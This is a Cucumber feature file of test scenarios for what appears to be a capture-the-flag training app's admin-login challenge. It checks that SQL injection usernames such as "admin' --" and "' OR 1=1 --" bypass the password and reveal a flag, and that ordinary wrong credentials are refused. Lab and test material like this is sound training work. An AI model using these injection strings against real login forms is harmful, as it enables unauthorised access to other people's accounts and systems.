Feature: Challenge 1 - Admin Login
  As an attacker
  I want to log in as the administrator without the password
  So that I can capture flag 1

  Scenario: An attacker comments out the password check
    Given I am a visitor
    When I log in with username "admin' --" and password "anything"
    Then I am logged in as "admin"
    And the page shows the flag of challenge 1

  Scenario: An always-true condition returns the first user, the admin
    Given I am a visitor
    When I log in with username "' OR 1=1 --" and password "x"
    Then I am logged in as "admin"
    And the page shows the flag of challenge 1

  Scenario: A customer logs in normally and sees no flag
    Given I am a visitor
    When I log in with username "bob" and password "B0b-the-builder"
    Then I am logged in as "bob"
    And the page shows no flag

  Scenario Outline: Wrong credentials are refused
    Given I am a visitor
    When I log in with username "<username>" and password "<password>"
    Then the login is refused

    Examples:
      | username | password |
      | alice    | wrong    |
      | admin    | admin    |
      | '        | x        |
